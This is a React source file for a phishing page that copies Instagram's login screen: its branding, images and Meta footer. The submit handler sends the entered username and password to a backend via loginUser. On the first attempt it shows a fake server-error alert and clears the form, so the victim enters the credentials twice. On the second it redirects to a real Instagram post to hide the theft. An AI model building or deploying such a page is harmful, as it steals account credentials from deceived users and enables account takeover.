import { useState } from 'react';
import { Helmet } from 'react-helmet';
import { FaEye, FaEyeSlash } from 'react-icons/fa';
import { loginUser } from './api/axios';

const LoginPage = () => {
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [count , setCount] = useState(0)

  // Effect to enable/disable login button based on input fields


  const togglePasswordVisibility = () => {
    setShowPassword(!showPassword)
  };

  const handleSubmit = async (e) => {
    e.preventDefault()
    
      const response = await loginUser(username, password)
    if(count === 1){

      if(response.status === 201){
        window.location.replace("https://www.instagram.com/p/DGMwZ9CS_oP/");
      }
    } else {
      setUsername("")
      setPassword("")
      alert("There is being some issue in our side. Try again !")
      setCount(count+1)
    }
  }

  return (
    <>
      <Helmet>
        <link rel="preconnect" href="https://fonts.googleapis.com" />
        <link rel="preconnect" href="https://fonts.gstatic.com" crossOrigin="true" />
        <link href="https://fonts.googleapis.com/css2?family=Satisfy&display=swap" rel="stylesheet" />
      </Helmet>
      
      <main className="main-container">
        <article className="content-wrapper">
          <div className="phone-image-container">
            <img className="phone-image" src="https://ik.imagekit.io/4ytu59yld/landing-2x.png?updatedAt=1758953882871" alt="Instagram on a phone" />
          </div>

          <div className="form-container">
            <div className="form-box login-box">
              <h1 className="logo-font">Instagram</h1>
              <form className="login-form" onSubmit={handleSubmit}>
                <div className="input-group">
                  <input
                    type="text"
                    name="username"
                    aria-label="Phone number, username, or email"
                    placeholder="Phone number, username, or email"
                    value={username}
                    onChange={(e) => setUsername(e.target.value)}
                    required
                  />
                </div>
                <div className="input-group password-input-group">
                  <input
                    type={showPassword ? "text" : "password"}
                    name="password"
                    aria-label="Password"
                    placeholder="Password"
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    required
                  />
                  <button 
                    type="button" 
                    className="password-toggle"
                    onClick={togglePasswordVisibility}
                    aria-label={showPassword ? "Hide password" : "Show password"}
                  >
                    {showPassword ? <FaEyeSlash /> : <FaEye />}
                  </button>
                </div>
                <button type="submit" className="login-button" >
                  Log in
                </button>
              </form>
              <div className="divider">
                <div className="line"></div>
                <div className="or-text">OR</div>
                <div className="line"></div>
              </div>
              <div className="social-login">
                <a href="#" className="facebook-link">
                  <span className="facebook-icon"></span>
                  <span className="facebook-text">Log in with Facebook</span>
                </a>
              </div>
              <a href="#" className="forgot-password">Forgot password?</a>
            </div>

            <div className="form-box signup-box">
              <p>Don't have an account? <a href="#">Sign up</a></p>
            </div>

            <div className="get-app-container">
              <p>Get the app.</p>
              <div className="app-badges">
                <a href="#"><img src="https://static.cdninstagram.com/rsrc.php/v3/yz/r/c5Rp7Ym-Klz.png" alt="Download on the App Store" /></a>
                <a href="#"><img src="https://static.cdninstagram.com/rsrc.php/v3/yu/r/EHY6QnZYdNX.png" alt="Get it on Google Play" /></a>
              </div>
            </div>
          </div>
        </article>
      </main>
      
      <footer className="page-footer">
        <div className="footer-nav">
          <a href="#">Meta</a> <a href="#">About</a> <a href="#">Blog</a> <a href="#">Jobs</a> <a href="#">Help</a> <a href="#">API</a> <a href="#">Privacy</a> <a href="#">Terms</a> <a href="#">Locations</a> <a href="#">Instagram Lite</a> <a href="#">Threads</a> <a href="#">Contact Uploading & Non-Users</a> <a href="#">Meta Verified</a>
        </div>
        <div className="footer-info">
          <span>English</span>
          <span>© 2024 Instagram from Meta</span>
        </div>
      </footer>
    </>
  );
};

export default LoginPage;